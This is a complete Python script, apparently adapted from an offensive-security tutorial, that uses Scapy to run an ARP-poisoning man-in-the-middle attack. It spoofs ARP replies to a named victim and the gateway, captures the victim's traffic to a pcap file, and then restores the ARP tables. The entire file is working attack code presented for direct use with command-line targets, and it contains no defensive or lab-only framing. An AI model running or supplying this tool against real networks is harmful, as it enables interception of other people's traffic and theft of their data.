import ipaddress
import os 
import sys 
import time 
import threading # Use threading to fix Python 3.14 serialization issues
from scapy.all import ARP, Ether, conf, sendp, sniff, srp, wrpcap

def get_mac(targetip, interface):
    """Broadcasts an ARP request frame to safely extract a destination MAC."""
    packet = Ether(dst='ff:ff:ff:ff:ff:ff') / ARP(op="who-has", pdst=targetip)
    resp, _ = srp(packet, timeout=2, retry=10, verbose=False, iface=interface)
    for sent_packet, received_packet in resp:
        return received_packet.src
    return None 

class Arper:
    def __init__(self, victim, gateway, interface='wlan0'):
        self.victim = victim 
        self.gateway = gateway
        self.interface = interface 
        conf.iface = interface
        conf.verb = 0 
        
        print(f'[*] Initializing interface: {interface}')
        self.gatewaymac = get_mac(gateway, interface)
        self.victimmac = get_mac(victim, interface)
        
        print(f'[*] Gateway ({gateway}) is at {self.gatewaymac}')
        print(f'[*] Victim ({victim}) is at {self.victimmac}')
        print('-' * 30)
        
        if not self.victimmac or not self.gatewaymac:
            print("[!] Critical Error: MAC lookup mapping failed. Exiting.")
            sys.exit(1)
            
        # Flag to control the background poisoning loop safely
        self.keep_poisoning = True

    def run(self):
        print(f'[*] Beginning the ARP poison. [CTRL-C to stop]')
        
        # Spawn the poisoning loop inside a standard background Thread
        self.poison_thread = threading.Thread(target=self.poison_worker)
        self.poison_thread.daemon = True # Allows script to exit on Ctrl+C cleanly
        self.poison_thread.start()
        
        # Keep the main thread on the foreground handling sniffing operations
        try:
            self.sniff_and_capture()
        except KeyboardInterrupt:
            self.cleanup()

    def poison_worker(self):
        """Continuously fires poison packets to victim and gateway."""
        # Use sendp with explicit Ether headers to avoid Layer 2 warning loops
        poison_victim = Ether(dst=self.victimmac) / ARP(
            op=2, psrc=self.gateway, pdst=self.victim, hwdst=self.victimmac
        )
        poison_gateway = Ether(dst=self.gatewaymac) / ARP(
            op=2, psrc=self.victim, pdst=self.gateway, hwdst=self.gatewaymac
        )

        while self.keep_poisoning:
            sys.stdout.write('.')
            sys.stdout.flush()
            sendp(poison_victim, verbose=False, iface=self.interface)
            sendp(poison_gateway, verbose=False, iface=self.interface)
            time.sleep(2)

    def sniff_and_capture(self, count=100):
        time.sleep(5) # Give the poison cycle a few seconds to take effect
        print(f'\n[*] Sniffing {count} network packets...')
        
        bpf_filter = f"ip host {self.victim}"
        packets = sniff(count=count, filter=bpf_filter, iface=self.interface)
        
        wrpcap('arper.pcap', packets)
        print('\n[*] 100 Packets Intercepted! Output saved safely inside: arper.pcap')
        self.cleanup()

    def cleanup(self):
        print('\n[*] Stopping background poisoning thread...')
        self.keep_poisoning = False
        self.poison_thread.join(timeout=2)
            
        print('[*] Re-broadcasting authentic physical ARP tables to network devices...')
        # Send explicit Layer 2 repair frames straight to targets
        restore_victim = Ether(dst=self.victimmac) / ARP(
            op=2, psrc=self.gateway, hwsrc=self.gatewaymac, pdst=self.victim, hwdst=self.victimmac
        )
        restore_gateway = Ether(dst=self.gatewaymac) / ARP(
            op=2, psrc=self.victim, hwsrc=self.victimmac, pdst=self.gateway, hwdst=self.gatewaymac
        )
        
        sendp(restore_victim, count=5, verbose=False, iface=self.interface)
        sendp(restore_gateway, count=5, verbose=False, iface=self.interface)
        print('[*] Script runtime complete.')


if __name__ == '__main__':
    if len(sys.argv) < 4:
        print("Usage: sudo python arper1.py <victim_ip> <gateway_ip> <interface_name>")
        sys.exit(1)
        
    victim_ip = sys.argv[1]
    gateway_ip = sys.argv[2]
    interface_name = sys.argv[3]
    
    myarp = Arper(victim_ip, gateway_ip, interface_name)
    myarp.run()

